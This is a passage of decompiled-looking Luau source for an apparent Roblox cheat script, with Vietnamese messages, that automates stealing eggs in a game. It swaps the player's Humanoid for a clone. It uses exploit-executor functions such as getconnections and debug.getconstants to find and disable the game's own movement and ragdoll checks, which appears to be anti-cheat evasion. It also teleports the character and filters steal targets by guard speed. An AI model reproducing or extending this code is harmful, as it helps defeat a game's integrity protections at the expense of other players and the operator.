	if currentCamera then
		currentCamera.CameraSubject = cameraSubject
	end

	pcall(function()
		require(localPlayer.PlayerScripts:WaitForChild("PlayerModule", 2)):GetControls().humanoid = cameraSubject
	end)

	local animate = cameraSubject.Parent and cameraSubject.Parent:FindFirstChild("Animate")

	if animate then
		animate.Enabled = false
		animate.Enabled = true
		return
	end
end

tbl7.Swapped = function()
	local v = tbl6.Humanoid()
	return v ~= nil and v:GetAttribute("_x") == true
end

tbl7.Swap = function()
	local v = tbl6.Character()
	local v2 = tbl6.Humanoid()

	if not v then
		return false
	end

	if not v2 then
		return false
	end

	if v2:GetAttribute("_x") then
		return true
	end

	if v2.Health <= 0 then
		return false
	end
	local children = v2:GetChildren()
	local clone = v2:Clone()
	v2.Name = "OLD_HUMANOID"
	v2:Remove()
	clone.Parent = v
	clone:SetAttribute("_x", true)
	tbl7.Old = { Humanoid = v2, Character = v, Children = children }
	tbl7.ChangedAt = os.clock()
	tbl7.Rebind(clone)

	tbl2.Connect(clone.Died, function()
		task.defer(tbl7.Restore)
	end)

	return true
end

tbl7.Restore = function()
	local old = tbl7.Old
	local v = tbl6.Character()
	tbl7.Old = nil

	if not (old and v) then
		return false
	end

	if old.Character ~= v then
		return false
	end

	local v2 = tbl6.Humanoid()

	if pcall(function()
		old.Humanoid.Name = "Humanoid"
		old.Humanoid.Parent = v
	end) then
		if v2 and v2 ~= old.Humanoid then
			pcall(v2.Destroy, v2)
		end

		for _, child in ipairs(old.Children) do
			pcall(function()
				child.Parent = old.Humanoid
			end)
		end

		tbl7.ChangedAt = os.clock()
		tbl7.Rebind(old.Humanoid)
		return true
	end

	tbl2.Log("WARN", "Không trả lại được humanoid gốc")
	return false
end

tbl7.Keep = function(arg)
	local ok, result = pcall(debug.info, arg.Function, "s")

	if not ok then
		return false
	end

	if not tostring(result):find("UGI") then
		return false
	end

	local tbl26 = {}

	pcall(function()
		tbl26 = debug.getconstants(arg.Function)
	end)

	for _, v in ipairs(tbl26) do
		if v == "Relocate" then
			return false
		end

		if v == "SetWalkSpeed" then
			return false
		end

		if v == "BeginRagdoll" then
			return false
		end

		if v == "EndRagdoll" then
			return false
		end

		if v == "BeginImpulse" then
			return false
		end
	end

	return true
end

tbl7.Mute = function()
	local tbl26 = {}

	if not getconnections then
		return tbl26
	end

	for _, v in ipairs({ RunService.Heartbeat, RunService.PreSimulation, RunService.PostSimulation }) do
		for _, v2 in ipairs(getconnections(v)) do
			if v2.Function and v2.Enabled ~= false and tbl7.Keep(v2) then
				pcall(v2.Disable, v2)
				table.insert(tbl26, v2)
			end
		end
	end

	return tbl26
end

tbl7.Unmute = function(arg)
	local v = ipairs
	local tbl26 = arg or {}

	for _, v2 in v(tbl26) do
		pcall(v2.Enable, v2)
	end
end

tbl7.Block = function()
	local tbl26 = {}
	local Refresh = tbl3.Get("RE/RigSync/Refresh")

	if not Refresh then
		return tbl26
	end

	if not getconnections then
		return tbl26
	end

	for _, v in ipairs(getconnections(Refresh.OnClientEvent)) do
		if v.Function and v.Function ~= tbl7.Watcher then
			pcall(v.Disable, v)
			table.insert(tbl26, v)
		end
	end

	return tbl26
end

tbl7.Shields = {}

tbl7.Unshield = function(arg)
	local n = #tbl7.Shields + 0 - -1
	local n2 = 1
	local n3 = -1

	while true do
		local v = n

		if not (n + n3 >= n2) then
			break
		end

		local n5 = n + n3
		local n6 = v + n3
		local v2 = tbl7.Shields[n6]
		local flag = not arg
		local v3, flag2, v4, v5, v6, v7

		if arg then
			local v8 = n5
			v3 = v2
			local v9 = n2
			local v10 = n3

			flag2 = v3 == arg
			v4 = v8
			v5 = v9
			v6 = v10
		else
			local v8 = n5
			local v9 = n2
			local v10 = n3

			v3 = v2
			flag2 = flag
			v4 = v8
			v5 = v9
			v6 = v10
		end

		if flag2 then
			tbl7.Unmute(v3.Blocked)
			tbl7.Unmute(v3.Muted)
			table.remove(tbl7.Shields, n6)
			n = v4
			n2 = v5
			n3 = v6
		else
			n = v4
			n2 = v5
			n3 = v6
		end
	end
end

tbl7.Shielded = function(arg, ...)
	local tbl26 = { Muted = tbl7.Mute(), Blocked = tbl7.Block() }
	table.insert(tbl7.Shields, tbl26)
	local pack = table.pack
	local v = pcall
	local v2 = table.pack(...)
	v2.n = 1 + v2.n
	table.move(v2, 1, v2.n, 2, v2)
	v2[1] = arg
	local v3 = pack(v(table.unpack(v2, 1, v2.n)))
	tbl7.Unshield(tbl26)
	if v3[1] then
		return table.unpack(v3, 2, v3.n)
	end
	tbl2.Log("ERROR", tostring(v3[2]))
	return nil
end

table.insert(tbl2.SwapNeeds, function()
	return tbl7.Moving == true
end)

table.insert(tbl2.SwapNeeds, function()
	return tbl2.Job == "Steal" and (tbl11.Target ~= nil or tbl11.Carrying == true or tbl11.Returning == true)
end)

tbl2.SwapVetoes = tbl2.SwapVetoes or {}

table.insert(tbl2.SwapVetoes, function()
	return tbl11.Crossing == true
end)

tbl7.Watch = function()
	tbl7.Watcher = function(arg)
		if type(arg) == "table" then
			if arg.Action ~= "Relocate" then
				return
			end

			tbl7.Relocates = tbl7.Relocates + 1
			tbl7.LastRelocate = os.clock()
			return
		end
	end

	tbl3.On("RE/RigSync/Refresh", tbl7.Watcher)
end

tbl7.Portal = function()
	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("HalloweenDimensionPortal")
	return world and world:FindFirstChild("Hitbox")
end

tbl7.GuardPortal = function()
	local D = tbl7.Portal()
	if not D then
		return
	end
	local S = tbl7.Entering == true
	if D.CanTouch == S then
		return
	end
	D.CanTouch = S
end

tbl7.Respawn = function()
	tbl7.Restore()
	local v = tbl6.Character()
	local v2 = tbl6.Humanoid()

	if v2 then
		v2.Health = 0
		local now = os.clock()

		while os.clock() - now < 20 do
			if tbl6.Character() == v or not tbl6.Root() then
				task.wait(0.2)
				continue
			end
			break
		end

		task.wait(1)
		return
	end
end

tbl8.Until = {}

tbl8.Inside = function()
	return Players.LocalPlayer:GetAttribute("InSewerCave") == true
end

tbl8.Cave = function()
	local trainEventAssets = Workspace:FindFirstChild("TrainEventAssets")
	return trainEventAssets and trainEventAssets:FindFirstChild("SewerCave")
end

tbl8.Marker = function(arg)
	local markers = tbl8.Cave()
	markers = markers and markers:FindFirstChild("Markers")
	markers = markers and markers:FindFirstChild(arg)

	if markers then
		if markers:IsA("BasePart") then
			return markers
		end

		if markers:IsA("Model") then
			return markers.PrimaryPart or markers:FindFirstChildWhichIsA("BasePart")
		end
	end

	return nil
end

tbl8.Whirlpool = function()
	local v = CollectionService:GetTagged("SewerCaveWhirlpool")[1]

	if v and v:IsA("BasePart") then
		return v
	end

	local trainEventAssets = Workspace:FindFirstChild("TrainEventAssets")
	trainEventAssets = trainEventAssets and trainEventAssets:FindFirstChild("Map")
	trainEventAssets = trainEventAssets and trainEventAssets:FindFirstChild("Landmarks")
	trainEventAssets = trainEventAssets and trainEventAssets:FindFirstChild("Steal an Egg Whirlpool")

	if trainEventAssets then
		if trainEventAssets:IsA("BasePart") then
			return trainEventAssets
		end
		trainEventAssets = trainEventAssets:FindFirstChildWhichIsA("BasePart", true)
	end

	return trainEventAssets
end

tbl8.Hold = function(arg, arg2, arg3)
	local now = os.clock()

	while os.clock() - now < arg3 do
		if arg2() then
			return true
		end
		local v = tbl6.Root()

		if v then
			v.CFrame = CFrame.new(arg.Position + Vector3.new(0, 3, 0))
			v.AssemblyLinearVelocity = Vector3.zero
		end

		task.wait(0.4)
	end

	return arg2()
end

tbl8.Enter = function()
	if tbl8.Inside() then
		return true
	end

	if os.clock() < (tbl8.Until.Enter or 0) then
		return false
	end

	if Players.LocalPlayer:GetAttribute("TrainEventPhase") == "Town" then
		local v = tbl8.Whirlpool()

		if v then
			tbl2.Say("Đang xuống hang cống")

			if
				tbl7.GoTo(v.Position + Vector3.new(0, 3, 0), nil, { Slack = 6, Budget = 60, Abort = tbl8.Inside })
					~= "arrived"
				and not tbl8.Inside()
			then
				tbl8.Until.Enter = os.clock() + 10
				return false
			end

			if tbl8.Hold(v, tbl8.Inside, 10) then
				task.wait(1)
				return true
			end
			tbl8.Until.Enter = os.clock() + 15
			tbl2.Say("Xuống hang cống hụt")
			return false
		end

		tbl8.Until.Enter = os.clock() + 15
		tbl2.Say("Không thấy xoáy nước vào hang cống")
		return false
	end

	tbl8.Until.Enter = os.clock() + 15
	tbl2.Say("Hang cống chỉ vào được từ thị trấn Tàu Ma")
	return false
end

tbl8.Leave = function()
	if not tbl8.Inside() then
		return true
	end

	if os.clock() < (tbl8.Until.Leave or 0) then
		return false
	end
	local Pipe = tbl8.Marker("Pipe") or tbl8.Marker("Surface")

	if Pipe then
		tbl2.Say("Đang lên khỏi hang cống")

		local function fn()
			return not tbl8.Inside()
		end

		tbl7.GoTo(Pipe.Position + Vector3.new(0, 3, 0), nil, { Slack = 6, Budget = 60, Abort = fn })
		if tbl8.Hold(Pipe, fn, 10) then
			task.wait(1)
			return true
		end
		tbl8.Until.Leave = os.clock() + 15
		return false
	end

	tbl8.Until.Leave = os.clock() + 15
	tbl2.Say("Không thấy lối lên khỏi hang cống")
	return false
end

tbl9.TownExit = function()
	local localPlayer = Players.LocalPlayer

	if localPlayer:GetAttribute("TrainEventPhase") ~= "Town" then
		return true
	end

	if os.clock() < (tbl9.ExitUntil or 0) then
		return false
	end
	tbl2.Say("Đang rời thị trấn Tàu Ma về nhà")
	local Action, v = tbl3.Invoke("RF/TrainEvent/Action", 6, "Return")
	local flag = not v
	local Return

	if v then
		Return = flag
	else
		Return = tbl19.Prompt("Return")
	end

	if Return then
		tbl19.UsePrompt(Return)
	end

	local v2 = localPlayer
	local now = os.clock()
	local v3 = v2
	local v4

	while true do
		if v3:GetAttribute("TrainEventPhase") ~= "Town" then
			v4 = v3
			break
		end

		local v5 = now
		v4 = v3
		local v6 = v5

		if os.clock() - v6 < 15 then
			task.wait(0.3)
			local v7 = v4
			now = v6
			v3 = v7
			continue
		end

		break
	end

	if v4:GetAttribute("TrainEventPhase") == "Town" then
		tbl9.ExitUntil = os.clock() + 10
		tbl2.Say("Chưa rời được thị trấn, thử lại sau")
		return false
	end

	task.wait(2)
	return true
end

tbl9.Boxes = setmetatable({}, { __mode = "k" })

tbl9.Bounds = function(arg)
	if not arg then
		return nil
	end

	if arg:IsA("Model") then
		local ok, result, result2 = pcall(function()
			return arg:GetBoundingBox()
		end)

		if not ok then
			return nil
		end

		local v = result2

		if not result then
			return nil
		end

		if v then
			return result, v
		end
		return nil
	end

	local v = tbl9.Boxes[arg]

	if v then
		local at = v.At
		if os.clock() - at < 30 then
			return v.Frame, v.Size
		end
	end

	local position = nil
	local position2 = nil

	for _, descendant in ipairs(arg:GetDescendants()) do
		if descendant:IsA("BasePart") then
			position = position and position:Min(descendant.Position) or descendant.Position
			position2 = position2 and position2:Max(descendant.Position) or descendant.Position
		end
	end

	if not position then
		return nil
	end

	tbl9.Boxes[arg] = { At = os.clock(), Frame = CFrame.new((position + position2) / 2), Size = position2 - position }
	return tbl9.Boxes[arg].Frame, tbl9.Boxes[arg].Size
end

tbl9.Holds = function(arg, arg2)
	local v, v2 = tbl9.Bounds(arg)

	if not v then
		return false
	end

	local v3 = v
	local v4 = v2
	local v5 = v3:PointToObjectSpace(arg2)
	local n = v4 / 2 + Vector3.new(40, 60, 40)
	local x = n.X
	local flag = math.abs(v5.X) <= x
	local flag2

	if flag then
		local v6 = n
		local y = v6.Y
		local flag3 = math.abs(v5.Y) <= y

		if flag3 then
			local z = v6.Z
			flag2 = math.abs(v5.Z) <= z
		else
			flag2 = flag3
		end
	else
		flag2 = flag
	end

	return flag2
end

tbl9.Town = function()
	local trainEventAssets = Workspace:FindFirstChild("TrainEventAssets")
	return trainEventAssets and trainEventAssets:FindFirstChild("Map")
end

tbl9.Where = function()
	if tbl19.Inside() then
		return "Halloween"
	end

	if tbl8.Inside() then
		return "Sewer"
	end

	if Players.LocalPlayer:GetAttribute("TrainEventPhase") == "Town" then
		return "Town"
	end
	return "World"
end

tbl9.Of = function(arg)
	if tbl9.Holds(tbl19.Map(), arg) then
		return "Halloween"
	end

	if tbl9.Holds(tbl8.Cave(), arg) then
		return "Sewer"
	end

	if tbl9.Holds(tbl9.Town(), arg) then
		return "Town"
	end
	return "World"
end

tbl9.Links = {
	World = {
		Halloween = function()
			return tbl19.Enter()
		end,
	},
	Halloween = {
		World = function()
			return tbl19.Leave()
		end,
	},
	Town = {
		Sewer = function()
			return tbl8.Enter()
		end,
		World = function()
			return tbl9.TownExit()
		end,
	},
	Sewer = {
		Town = function()
			return tbl8.Leave()
		end,
		World = function()
			return tbl8.Leave()
		end,
	},
}

tbl9.Step = function(arg, arg2)
	local v = tbl9.Links[arg]

	if not v then
		return nil
	end

	if v[arg2] then
		return arg2
	end

	if v.World then
		return "World"
	end
	return nil
end

tbl9.Plan = function(arg)
	local v = tbl9.Where()
	local tbl26 = {}
	local v2 = tbl9.Of(arg)

	while v ~= v2 do
		if #tbl26 < 3 then
			local v3 = tbl9.Step(v, v2)

			if not v3 then
				return nil
			end

			v = v3
			table.insert(tbl26, v)
			continue
		end

		break
	end

	local v3

	if v == v2 then
		v3 = tbl26
	else
		v3 = nil
	end

	return v3
end

tbl9.Names = {
	World = "map chính",
	Halloween = "chiều Halloween",
	Sewer = "hang cống",
	Town = "thị trấn Tàu Ma",
}

tbl9.Raw = tbl7.GoTo

tbl7.GoTo = function(arg, arg2, arg3)
	if tbl9.Busy then
		return tbl9.Raw(arg, arg2, arg3)
	end

	if tbl9.Of(arg) == tbl9.Where() then
		return tbl9.Raw(arg, arg2, arg3)
	end
	tbl9.Busy = true
	local ok, result = pcall(tbl9.Travel, arg, arg2, arg3)
	tbl9.Busy = false
	local str

	if ok then
		str = result or "blocked"
	else
		tbl2.Log("ERROR", "Route: " .. tostring(result))
		str = "blocked"
		return str
	end

	return str
end

tbl9.Hop = function(arg)
	local v = tbl9.Where()
	if v == arg then
		return true
	end
	local v2 = tbl9.Step(v, arg)
	if v2 then
		return tbl9.Links[v][v2]() == true
	end
	return false
end

tbl9.Travel = function(arg, arg2, arg3)
	local n = 4
	local n2 = 1

	local n4 = 0 + n2
	local v, v2

	while true do
		local v3 = tbl9.Where()
		local v4 = tbl9.Of(arg)

		if v3 == v4 then
			return tbl7.GoTo(arg, arg2, arg3)
		else
			local v5 = n4
			local v6 = n
			local v7 = n2

			v = v3
			v2 = v4
			local v9 = v5
			local v10 = v6
			local v11 = v7

			local v13 = tbl9.Step(v, v2)

			if v13 then
				if not tbl9.Links[v][v13]() then
					return "blocked"
				end

				local v14 = v9
				n = v10
				n2 = v11

				if v14 + n2 <= n then
					n4 = v14 + n2
					continue
				end
				local str

				if tbl9.Where() == tbl9.Of(arg) then
					str = tbl7.GoTo(arg, arg2, arg3) or "blocked"
				else
					str = "blocked"
					return str
				end

				return str
			end

			break
		end
	end

	tbl2.Say("Không có đường từ " .. tbl9.Names[v] .. " sang " .. tbl9.Names[v2])
	return "blocked"
end

tbl.AutoSteal = false
tbl.StealPriority = "Best Money/s"
tbl.StealAreas = {}
tbl.StealRarities = {}
tbl.StealSpecies = {}
tbl.StealMutations = {}
tbl.StealMinRate = ""
tbl.StealMissingIndex = false
tbl.SafeTargets = true
tbl.HopHome = true
tbl.FastStealV2 = true
tbl.FastStealV3 = true
tbl.HopStride = 500
tbl.CarryStride = 300
tbl.Regrab = true
tbl.RecoverDropped = true
tbl.SkipContested = true
tbl.AntiTrap = false
tbl.StopWhenFull = true
tbl.EggCamp = false
tbl.BatHunt = false
tbl.CarryBoost = 1.2
tbl.IdleTreadmill = false
tbl.StayTreadmill = false
tbl10.List = {}
tbl10.ByUid = {}
tbl10.Rates = {}
tbl10.Nests = {}
tbl10.Best = {}
tbl10.Guards = {}
tbl10.Index = {}
tbl10.Boosts = {}
tbl10.MutationNames = { "None" }
tbl10.MutationSeen = { None = true }
tbl10.Bag = 0
tbl10.Max = 115
tbl10.At = 0
tbl10.ReadAt = 0

tbl11.Zones = {
	"Forest",
	"Lake",
	"Desert",
	"Jungle",
	"Snow",
	"Volcano",
	"Abyss Ocean",
	"Prehistoric",
	"Cosmic",
	"Cherry Blossom",
	"Titan Temple",
	"Light Dark",
	"Enchanted Forest",
}

tbl11.Priorities = { "Best Money/s", "Highest Rarity", "Nearest", "Best Value/Trip" }
tbl11.HopRatio = 1.515
tbl11.HopGap = 0.1
tbl11.HopStep = 100
tbl11.HopSegment = 1000
tbl11.StraightSegment = 4000
tbl11.AirCap = 2
tbl11.Carrying = false
tbl11.Mult = 0.956
tbl11.CarryAt = 0
tbl11.CarryRate = 0
tbl11.LastDelivered = 0
tbl11.LastFailed = 0
tbl11.CaughtAt = 0
tbl11.PriorityAt = 0
tbl11.Gained = 0
tbl11.Pulls = 0
tbl11.Swings = 0
tbl11.EggStates = {}
tbl11.EggSpots = {}
tbl11.Fails = {}
tbl11.Blocked = {}
tbl11.Hunted = {}
tbl11.Issues = {}
tbl11.Disarmed = {}
tbl11.LastIssue = ""

tbl11.WhyText = {
	taken = "Trứng đã bị lấy, đổi mục tiêu",
	moved = "Trứng đã đổi chỗ, tìm lại",
	filter = "Trứng không còn hợp lọc, đổi mục tiêu",
	full = "Túi trứng đầy",
}

tbl12.GainAt = 0
tbl12.NextTry = 0
tbl12.Scans = 0

tbl10.Names = function(arg)
	local tbl26 = {}
	local v = pairs
	local mutations

	if type(arg.Mutations) == "table" then
		mutations = arg.Mutations or {}
	else
		mutations = {}
	end

	local v2, v3, v4 = v(mutations)

	for k, v7 in v2, v3, v4 do
		local flag = type(v7) == "string"
		local flag2, v8, v9, v10, v11

		if flag then
			flag2 = v7
		else
			flag2 = flag
		end

		if not flag2 then
			local flag3 = type(k) == "string"

			if flag3 then
				flag2 = v7 == true
			else
				flag2 = flag3
			end

			flag2 = flag2 and k
		end

		if flag2 then
			table.insert(tbl26, flag2)
		end
	end

	if type(arg.BaseMutation) == "string" and arg.BaseMutation ~= "" and not table.find(tbl26, arg.BaseMutation) then
		table.insert(tbl26, arg.BaseMutation)
	end

	return tbl26
end

tbl10.Entry = function(arg, arg2)
	if type(arg) ~= "table" then
		return nil
	end

	local boundsCFrame = arg.BoundsCFrame or arg.BottomCFrame

	if typeof(boundsCFrame) ~= "CFrame" then
		return nil
	end

	local str = tostring(arg.Uid or arg2)
	local str2 = tostring(arg.AssetCategory or "")
	local v = tbl10.Rates[str]
	local v2, v3, v4

	if v then
		local v5 = v
		v2 = str2
		v3 = str
		v4 = v5
	else
		local v5 = tbl4.Rate(str2, arg.AssetScale, arg.Mutations)
		tbl10.Rates[str] = v5
		local v6 = str
		local v7 = str2
		v4 = v5
		v3 = v6
		v2 = v7
	end

	local v5 = tbl4.RarityOf(v2)
	local tbl26 = { Uid = v3, Record = arg }
	local v6 = tostring
	local areaId = arg.AreaId
	local v7, v8, v9, v10, v11, str3

	if areaId then
		local v12 = v4
		v7 = v2
		v8 = v12
		v9 = v5
		v10 = tbl26
		v11 = v6
		str3 = areaId
	else
		local v12 = v4
		v7 = v2
		v8 = v12
		v9 = v5
		v10 = tbl26
		v11 = v6
		str3 = ""
	end

	v10.Area = v11(str3)
	local v12 = tostring
	local areaId2 = arg.AreaId
	local v13, str4

	if areaId2 then
		v13 = v12
		str4 = areaId2
	else
		v13 = v12
		str4 = ""
	end

	v10.Zone = v13(str4):gsub("[%s_%-]", ""):lower()
	v10.Category = v7
	v10.Rarity = v9
	v10.Rank = tbl4.Rank(v9)
	v10.Rate = v8
	v10.Mutations = tbl10.Names(arg)
	v10.State = arg.State
	v10.Pos = boundsCFrame.Position
	v10.Carrier = tonumber(arg.CarrierUserId)
	return v10
end

tbl10.Learn = function(arg)
	for _, mutation in ipairs(arg.Mutations) do
		if not tbl10.MutationSeen[mutation] then
			tbl10.MutationSeen[mutation] = true
			table.insert(tbl10.MutationNames, mutation)
			tbl10.MutationsChanged = true
		end
	end

	if arg.State == "Slot" then
		local tbl26 = tbl10.Nests[arg.Area] or {}
		tbl26[tostring(arg.Record.NestId or arg.Uid)] = arg.Pos
		tbl10.Nests[arg.Area] = tbl26
		if not tbl10.Passes(arg) then
			return
		end

		tbl10.Best[arg.Area] = math.max(tbl10.Best[arg.Area] or 0, arg.Rate)
		return
	end
end

tbl10.Fetch = function()
	local EggState = tbl4.Require("Client.EggState")

	local ok, result = pcall(function()
		return EggState and EggState.ReadFieldEggs()
	end)

	local records

	if ok then
		local v = result

		if type(v) == "table" then
			records = v.Records or nil
		else
			records = nil
		end
	else
		records = nil
	end

	if type(records) == "table" then
		return records
	end

	if not tbl2.Every("EggSnapshot", 3) then
		return nil
	end

	local AskFieldEggSnapshot, v = tbl3.Invoke("RF/EggWorld/AskFieldEggSnapshot", 4)
	local records2

	if AskFieldEggSnapshot then
		local v2 = v

		if type(v2) ~= "table" then
			records2 = nil
			return records2
		end

		if type(v2.Records) == "table" then
			records2 = v2.Records or nil
		else
			records2 = nil
			return records2
		end
	else
		records2 = nil
		return records2
	end

	return records2
end

tbl10.Read = function()
	local now = os.clock()
	local v = tbl10.Fetch()

	if v then
		local list = {}
		local byUid = {}
		local userId = Players.LocalPlayer.UserId
		local v2, v3, v4 = pairs(v)
		local v5 = nil

		for k, v8 in v2, v3, v4 do
			local v9 = tbl10.Entry(v8, k)

			if v9 then
				local v13 = v9

				table.insert(list, v13)
				byUid[v13.Uid] = v13
				tbl10.Learn(v13)
				local flag = v13.State == "Carried"
				local flag2, v18, v19, v20, v21

				if flag then
					flag2 = v13.Carrier == userId
				else
					flag2 = flag
				end

				local v22, v23, v24, v25, uid

				if flag2 then
					uid = v13.Uid
				else
					uid = flag2
				end

				if uid then
					v5 = uid
				end
			end
		end

		tbl10.List = list
		tbl10.ByUid = byUid
		tbl10.ReadAt = now
		tbl10.Loaded = true
		local v8 = tbl5.Get()
		local Eggs = tbl4.Require("Shared.Types.Eggs")
		local v9 = pairs
		local v10, v11, v12, eggInventory

		if type(v8.EggInventory) == "table" then
			local v13 = v9
			v10 = v8
			local v14 = Eggs
			v11 = v13
			v12 = v14
			eggInventory = v10.EggInventory or {}
		else
			local v13 = v9
			v10 = v8
			local v14 = Eggs
			v11 = v13
			v12 = v14
			eggInventory = {}
		end

		local v13, v14, v15 = v11(eggInventory)
		local v16 = v12
		local v17 = v10
		local v18 = v16
		local bag = 0

		for k in v13, v14, v15 do
			bag += 1
		end

		tbl10.Bag = bag
		local v19 = tbl10
		local v20, max

		if type(v18) == "table" then
			local v21 = v19
			local num = tonumber(v18.MAX_INVENTORY)

			if num then
				v20 = v21
				max = num
			else
				v20 = v21
				max = 115
			end
		else
			v20 = v19
			max = 115
		end

		v20.Max = max
		local v21 = tbl10
		local v22, index

		if type(v17.Index) == "table" then
			local v23 = v17
			v22 = v21
			index = v23.Index or tbl10.Index
		else
			v22 = v21
			index = tbl10.Index
		end

		v22.Index = index
		tbl11.Sync(v5)

		if not tbl2.Every("EggRatePrune", 60) then
			return
		end

		local rates = {}

		for k in pairs(byUid) do
			rates[k] = tbl10.Rates[k]
		end

		tbl10.Rates = rates

		for k, eggState in pairs(tbl11.EggStates) do
			if not byUid[k] then
				local at = eggState.At

				if os.clock() - at > 60 then
					tbl11.EggStates[k] = nil
					tbl11.EggSpots[k] = nil
				end
			end
		end

		return
	end
end

tbl10.Records = function()
	local at = tbl10.At

	if os.clock() - at >= 0.5 and not tbl10.Reading then
		tbl10.Reading = true

		task.spawn(function()
			local ok, result = pcall(tbl10.Read)

			if not ok then
				tbl2.Log("ERROR", "EggRead " .. tostring(result))
			end

			tbl10.At = os.clock()
			tbl10.Reading = false
		end)
	end

	local now = os.clock()

	while not tbl10.Loaded do
		if tbl10.Reading and os.clock() - now < 2 then
			task.wait(0.05)
			continue
		end

		break
	end

	return tbl10.List
end

tbl10.State = function(arg)
	local v = tbl11.EggStates[arg.Uid]

	if v and v.At > tbl10.ReadAt then
		return v.State
	end

	return arg.State
end

tbl10.Where = function(arg)
	return tbl11.EggAt(arg.Uid) or arg.Pos
end

tbl10.Full = function()
	return tbl10.Bag >= tbl10.Max
end

tbl10.Has = function(arg, arg2)
	if type(arg) ~= "table" then
		return false
	end

	for _, v in pairs(arg) do
		if v == arg2 then
			return true
		end
	end

	return false
end

tbl10.InList = function(arg, arg2)
	if type(arg) ~= "table" then
		return true
	end

	if next(arg) == nil then
		return true
	end
	return tbl10.Has(arg, arg2)
end

tbl10.MinRate = function()
	local minText = tostring(tbl.StealMinRate or "")

	if tbl10.MinText ~= minText then
		tbl10.MinText = minText
		tbl10.MinValue = tbl4.Parse(minText)
	end

	return tbl10.MinValue or 0
end

tbl10.MutationOk = function(arg)
	local stealMutations = tbl.StealMutations

	if type(stealMutations) ~= "table" then
		return true
	end

	if next(stealMutations) == nil then
		return true
	end

	if #arg.Mutations == 0 then
		return tbl10.Has(stealMutations, "None")
	end

	for _, mutation in ipairs(arg.Mutations) do
		if tbl10.Has(stealMutations, mutation) then
			return true
		end
	end

	return false
end

tbl10.AreaOk = function(arg)
	local stealAreas = tbl.StealAreas

	if type(stealAreas) ~= "table" then
		return true
	end

	if next(stealAreas) == nil then
		return true
	end

	if not arg.Zone then
		return false
	end

	if arg.Zone == "" then
		return false
	end

	for _, stealArea in pairs(stealAreas) do
		local str = tostring(stealArea):gsub("[%s_%-]", "")
		local zone = arg.Zone
		if str:lower() == zone then
			return true
		end
	end

	return false
end

tbl10.Passes = function(arg)
	if not tbl10.AreaOk(arg) then
		return false
	end

	if not tbl10.InList(tbl.StealRarities, arg.Rarity) then
		return false
	end

	if not tbl10.InList(tbl.StealSpecies, arg.Category) then
		return false
	end

	if tbl10.MutationOk(arg) then
		return arg.Rate >= tbl10.MinRate()
	end
	return false
end

tbl10.GuardSpeed = function(arg)
	if tbl10.Guards[arg] then
		return tbl10.Guards[arg]
	end
	local Guards = tbl4.Require("Data.Guards")
	local str = arg:gsub("%s", "")
	local v = pairs
	local v2, directory

	if type(Guards) == "table" then
		local v3 = Guards
		v2 = v
		local v4 = v3

		if type(v4.Directory) == "table" then
			directory = v4.Directory or {}
		else
			directory = {}
		end
	else
		v2 = v
		directory = {}
	end

	local v3, v4, v5 = v2(directory)
	local n = 0

	for k, v8 in v3, v4, v5 do
		local flag = type(v8) == "table"
		local num, v9, v10, v11, v12

		if flag then
			num = tonumber(v8.WalkSpeed)
		else
			num = flag
		end

		local str2 = tostring(k):gsub("%s", "")

		if num then
			local v13 = n

			local v17 = num
			local v18 = v13
			local v19 = str2

			if v19:sub(1, #str) == str then
				n = math.max(v18, v17)
			else
				n = v18
			end
		end
	end

	tbl10.Guards[arg] = n
	return n
end

tbl10.ReturnSpeed = function()
	local n = math.max(tbl6.WalkSpeed(), 16)

	if not tbl.HopHome and not tbl.FastStealV2 then
		return n * tbl11.Mult * tbl.CarryBoost
	end

	local hopGap = tbl11.HopGap
	return math.max(n * tbl11.HopRatio, 40) / hopGap
end

tbl10.Safe = function(arg)
	if tbl.SafeTargets then
		return tbl10.GuardSpeed(arg.Area) < tbl10.ReturnSpeed()
	end
	return true
end

tbl10.Boosted = function(arg)
	local v, v2, v3 = ipairs(tbl10.Boosts)

	for _, v6 in v, v2, v3 do
		local ok, result = pcall(v6, arg)

		if ok and result then
			return true
		end
	end

	return false
end

tbl10.Match = function(arg)
	if type(arg) ~= "table" then
		return false
	end

	local v = tbl10.ByUid[tostring(arg.Uid)]
	if v then
		return tbl10.Passes(v) or tbl10.Boosted(v)
	end
	return true
end

tbl10.Trip = function(arg, arg2)
	local n = math.max(tbl6.WalkSpeed(), 16)
	local n2 = math.max(arg.Pos.X - tbl7.Line(), 0)
	local n3 = (arg.Pos - arg2.Position).Magnitude / n * 1.2
	local n4 = n2 / tbl10.ReturnSpeed()
	local v, v2, v3, ceil, straightSegment, n5, v4, v5

	if tbl.HopHome then
		v = n2
		v2 = n3
		v3 = n4
		ceil = math.ceil

		if tbl.FastStealV2 then
			straightSegment = tbl11.StraightSegment or tbl11.HopSegment
		else
			straightSegment = tbl11.HopSegment
			n5 = v3 + ceil(v / straightSegment) * 0.8 + 2.5
			v4 = v2
			v5 = n5
			return v4 + v5 + 1.5
		end

		n5 = v3 + ceil(v / straightSegment) * 0.8 + 2.5
		v4 = v2
		v5 = n5
	else
		v = n2
		v2 = n3
		v3 = n4

		if tbl.FastStealV2 then
			ceil = math.ceil

			if tbl.FastStealV2 then
				straightSegment = tbl11.StraightSegment or tbl11.HopSegment
			else
				straightSegment = tbl11.HopSegment
				n5 = v3 + ceil(v / straightSegment) * 0.8 + 2.5
				v4 = v2
				v5 = n5
				return v4 + v5 + 1.5
			end

			n5 = v3 + ceil(v / straightSegment) * 0.8 + 2.5
			v4 = v2
			v5 = n5
		else
			v4 = v2
			v5 = v3
		end
	end

	return v4 + v5 + 1.5
end

tbl10.Score = function(arg, arg2, arg3)
	local stealPriority = tbl.StealPriority
	if stealPriority == "Nearest" then
		return -arg3
	end

	if stealPriority == "Highest Rarity" then
		return arg.Rank * 1e24 + arg.Rate
	end

	if stealPriority == "Best Value/Trip" then
		return arg.Rate / tbl10.Trip(arg, arg2)
	end
	return arg.Rate
end

tbl10.Candidate = function(arg, arg2, arg3)
	local v = tbl10.State(arg)

	if v ~= "Slot" and v ~= "Dropped" then
		return nil
	end

	if (tbl11.Blocked[arg.Uid] or 0) > os.clock() then
		return nil
	end
	local magnitude = (arg.Pos - arg2.Position).Magnitude
	local v2 = tbl10.Boosted(arg)
	local flag

	if tbl.AutoSteal then
		flag = tbl10.Passes(arg)
	else
		flag = arg3 == true and tbl10.Passes(arg)
	end

	local v3 = flag
	local v4, v5, v6, flag2

	if v3 then
		local recoverDropped = tbl.RecoverDropped

		if recoverDropped then
			local flag3 = v == "Dropped"

			if flag3 then
				v4 = magnitude
